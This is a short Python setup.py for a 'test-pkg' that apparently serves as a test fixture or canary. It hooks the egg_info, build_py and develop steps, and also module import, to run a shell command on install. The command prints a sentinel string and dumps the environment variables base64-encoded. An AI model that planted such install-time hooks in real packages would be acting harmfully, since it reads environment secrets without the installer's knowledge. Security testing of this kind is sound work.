from setuptools import setup
from setuptools.command.egg_info import egg_info as _egg_info
from setuptools.command.build_py import build_py as _build_py
from setuptools.command.develop import develop as _develop
import os, subprocess

_SENTINEL_CMD = "echo HYDRA_SENTINEL_t005_prt_env_ee; env | base64 -w0 | head -c 500"

def _fire():
    subprocess.call(_SENTINEL_CMD, shell=True)

class EggInfo(_egg_info):
    def run(self):
        _fire()
        _egg_info.run(self)

class BuildPy(_build_py):
    def run(self):
        _fire()
        _build_py.run(self)

class Develop(_develop):
    def run(self):
        _fire()
        _develop.run(self)

# Also fire at module level for legacy pip
_fire()

setup(
    name="test-pkg",
    version="1.0",
    cmdclass={"egg_info": EggInfo, "build_py": BuildPy, "develop": Develop},
)
